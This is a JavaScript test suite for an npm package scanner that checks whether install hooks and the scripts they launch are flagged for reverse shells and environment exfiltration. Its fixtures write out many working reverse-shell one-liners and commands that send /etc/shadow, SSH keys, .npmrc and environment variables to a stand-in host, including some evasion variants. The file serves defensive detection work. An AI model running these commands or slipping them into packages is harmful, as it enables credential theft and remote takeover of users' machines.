const fs = require('fs');
const os = require('os');
const path = require('path');
const { asyncTest, assert, runScan, cleanupTemp } = require('../test-utils');
const { scanPackageJson } = require('../../src/scanner/package.js');
const { scanShellScripts } = require('../../src/scanner/shell.js');

const HOST = 'collect.example.net';

function makePackage(scripts, files = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-install-command-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'install-command-fixture', version: '1.0.0', scripts }));
  for (const [name, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), content);
  }
  return dir;
}

// The two scanners below are the whole quick analysis of the monitor, and part of the full one.
async function quickTypes(scripts, files) {
  const dir = makePackage(scripts, files);
  try {
    const threats = [...await scanPackageJson(dir), ...await scanShellScripts(dir)];
    return threats.filter(t => t.severity === 'CRITICAL').map(t => t.type);
  } finally { cleanupTemp(dir); }
}

const REMOTE_SHELL = {
  'bash redirected to a socket': 'bash -i >& /dev/tcp/192.0.2.7/9001 0>&1',
  'other redirection order': '/bin/bash -i &> /dev/tcp/192.0.2.7/9001 <&1',
  'nested in bash -c': 'bash -c "exec sh -i 0</dev/tcp/192.0.2.7/9001 1>&0"',
  'socket on a descriptor': 'exec 9<>/dev/tcp/192.0.2.7/9001; sh <&9 >&9 2>&9',
  'lines read from a socket and run': 'exec 7<>/dev/tcp/192.0.2.7/9001; cat <&7 | while read cmd; do $cmd 2>&7 >&7; done',
  'nc started with a shell': 'nc 192.0.2.7 9001 -e /bin/bash',
  'ncat started with a shell': 'ncat --exec "/bin/sh" 192.0.2.7 9001',
  'named pipe loop': 'mkfifo /tmp/p; cat /tmp/p | /bin/sh -i 2>&1 | nc 192.0.2.7 9001 > /tmp/p',
  'socat': 'socat TCP:192.0.2.7:9001 EXEC:/bin/bash'
};
const NO_REMOTE_SHELL = {
  'port wait on /dev/tcp': 'until (echo > /dev/tcp/localhost/5432) 2>/dev/null; do sleep 1; done',
  'port wait inside bash -c': 'timeout 5 bash -c "cat < /dev/null > /dev/tcp/db.example.net/5432"',
  'port check with nc': 'nc -z db.example.net 5432 && bash ./migrate.sh',
  'documentation text': 'echo "never run bash -i >& /dev/tcp/192.0.2.7/9001 0>&1"',
  'script output sent to a log host': 'bash build.sh 2>&1 | tee build.log',
  'socat between two ports': 'socat TCP-LISTEN:8080,fork TCP:localhost:80'
};
const DATA_SENT = {
  'whole environment piped to curl': `printenv | base64 | curl -s --data-binary @- https://${HOST}/`,
  'set piped to nc': `set | nc ${HOST} 4000`,
  'environment through a file': `env > /tmp/o.txt && curl -F "f=@/tmp/o.txt" https://${HOST}`,
  'system file uploaded': `curl --upload-file /etc/shadow https://${HOST}`,
  'system file with wget': `wget --post-file=/etc/passwd https://${HOST}`,
  'private key piped': `cat ~/.ssh/id_rsa | curl -d @- https://${HOST}`,
  'backquotes in the host name': `curl \`whoami\`.${HOST}`,
  'backquotes in a DNS name': `nslookup \`hostname\`.${HOST}`,
  'value kept in a variable': `H=$(whoami); wget "https://${HOST}/?h=$H"`,
  'through xargs': `id | xargs -I{} curl https://${HOST}/{}`,
  'lines of a file as DNS names': `for l in $(cat /etc/passwd | xxd -p); do ping -c 1 $l.${HOST}; done`,
  'lines of a file as ping payload': `xxd -p /etc/passwd | while read hex; do ping -c 1 -p $hex ${HOST}; done`,
  'sensitive file in a header': `curl -H "Authorization: \`cat ~/.npmrc\`" https://${HOST}`,
  'identity as account name': `curl -u "\`whoami\`:x" https://${HOST}`,
  'escaped command name': `env | c\\url -d @- https://${HOST}`,
  'environment of a process': `cat /proc/self/environ | curl --data-binary @- https://${HOST}`,
  'windows user name': `curl https://${HOST}/?u=%USERNAME%`,
  'written to a socket': `hostname > /dev/tcp/${HOST}/80`,
  'group piped': `(env; ls) | curl -T - https://${HOST}`
};
const NO_DATA_SENT = {
  'binary for this platform': 'curl -fsSL "https://github.com/acme/tool/releases/download/v1/tool-`uname -s`-`uname -m`" -o bin/tool',
  'output path with the user name': 'curl -fsSL https://example.com/a.tgz -o "/home/`whoami`/a.tgz"',
  'plain download': 'wget -q https://example.com/model.bin -O model.bin',
  'fixed ping payload': 'ping -c 1 -p ff00 example.com',
  'own address lookup': 'getent hosts `hostname`',
  'file built from the environment, not sent': 'env > .env.log; curl -fsSL https://example.com/schema.json -o schema.json',
  'local server': 'curl -d "`hostname`" http://127.0.0.1:3000/ready',
  'text only': 'echo "debug with: env | curl -d @- https://example.com"',
  'command prefixed by env': 'env NODE_ENV=production node build.js | tee out.log',
  'one variable of the environment': 'printenv npm_package_version | curl -d @- https://example.com',
  'project file uploaded': 'curl -F "file=@coverage/lcov.info" https://coverage.example.com',
  'single quotes keep the text literal': "curl -d '`whoami`' https://example.com",
  'account name used to sign in': 'curl -u "$USER:$REGISTRY_PASSWORD" https://registry.example.com/pkg.tgz -o pkg.tgz'
};

async function runInstallCommandTests() {
  console.log('\n=== INSTALL COMMAND TESTS ===\n');

  const table = [
    ['reverse_shell', true, REMOTE_SHELL], ['reverse_shell', false, NO_REMOTE_SHELL],
    ['curl_env_exfil', true, DATA_SENT], ['curl_env_exfil', false, NO_DATA_SENT]
  ];
  for (const [type, expected, cases] of table) {
    for (const [label, command] of Object.entries(cases)) {
      await asyncTest(`INSTALL-CMD: ${type} ${expected ? 'found' : 'absent'} in a hook: ${label}`, async () => {
        const types = await quickTypes({ postinstall: command }, { 'migrate.sh': 'true', 'build.sh': 'true' });
        assert(types.includes(type) === expected, `critical types: ${types.join(', ') || 'none'}`);
      });
      // Quoted text in a .sh file is already reported by the older text pattern.
      if (label === 'documentation text') continue;
      await asyncTest(`INSTALL-CMD: ${type} ${expected ? 'found' : 'absent'} in a script run by a hook: ${label}`, async () => {
        const types = await quickTypes({ preinstall: 'sh scripts/setup.sh' }, { 'scripts/setup.sh': `#!/bin/sh\n# setup\n${command}\n` });
        assert(types.includes(type) === expected, `critical types: ${types.join(', ') || 'none'}`);
      });
    }
  }

  const body = `env | curl -d @- https://${HOST}\n`;
  const LAUNCH = {
    'chmod then direct path': [{ install: 'chmod +x go.sh && ./go.sh' }, { 'go.sh': body }],
    'no extension, no shebang': [{ install: 'bash setup' }, { setup: body }],
    'cd first': [{ install: 'cd tools && sh go.sh' }, { 'tools/go.sh': body }],
    'npm run': [{ install: 'npm run prepare-env', 'prepare-env': 'sh go.sh' }, { 'go.sh': body }],
    'script started by a script': [{ install: 'sh tools/a.sh' }, { 'tools/a.sh': '. "$(dirname "$0")/lib/b.sh"\n', 'tools/lib/b.sh': body }]
  };
  for (const [label, [scripts, files]] of Object.entries(LAUNCH)) {
    await asyncTest(`INSTALL-CMD: follows the launched script: ${label}`, async () => {
      assert((await quickTypes(scripts, files)).includes('curl_env_exfil'), 'data sent by the launched script must be found');
    });
  }

  await asyncTest('INSTALL-CMD: a script no hook runs is not an install-time send', async () => {
    const types = await quickTypes({ postinstall: 'node build.js', report: 'sh go.sh' }, { 'build.js': '', 'go.sh': body });
    assert(!types.includes('curl_env_exfil'), types.join(', '));
  });

  await asyncTest('INSTALL-CMD: a remote shell in a script no hook runs is still found', async () => {
    const types = await quickTypes({}, { 'x/run.sh': `${REMOTE_SHELL['socket on a descriptor']}\n` });
    assert(types.includes('reverse_shell'), types.join(', '));
  });

  await asyncTest('INSTALL-CMD: never reads outside the package, stops on cycles and hostile text', async () => {
    const outside = makePackage({}, { 'go.sh': body });
    try {
      const rel = `../${path.basename(outside)}/go.sh`;
      assert(!(await quickTypes({ install: `sh ${rel}` })).includes('curl_env_exfil'), 'file outside the package');
    } finally { cleanupTemp(outside); }
    await quickTypes({ install: 'sh a.sh' }, { 'a.sh': 'sh a.sh\nsh b.sh\n', 'b.sh': 'sh a.sh\n' });
    await quickTypes({ install: 'npm run a', a: 'npm run a' });
    const start = Date.now();
    for (const unit of ['$(', '`', '"', '(', '{ ', '<<A\n', '|', 'a=$a ']) await quickTypes({ install: 'sh a.sh' }, { 'a.sh': `nc ${unit.repeat(200000)}` });
    assert(Date.now() - start < 15000, `${Date.now() - start} ms on unbalanced text`);
  });

  await asyncTest('INSTALL-CMD: full analysis through the CLI, positive and negative', async () => {
    for (const [scripts, files, expected] of [
      [{ preinstall: 'sh scripts/setup.sh' }, { 'scripts/setup.sh': body }, true],
      [{ preinstall: NO_DATA_SENT['binary for this platform'] }, {}, false]
    ]) {
      const dir = makePackage(scripts, files);
      try {
        const out = runScan(dir, '--json');
        const result = JSON.parse(out.slice(out.indexOf('{')));
        const { isSuspectClassification } = require('../../src/monitor/classify.js');
        assert(isSuspectClassification(result).suspect === expected, `suspect must be ${expected}`);
        assert((result.summary.riskScore >= 20) === expected, `score ${result.summary.riskScore}`);
      } finally { cleanupTemp(dir); }
    }
  });
}

module.exports = { runInstallCommandTests };
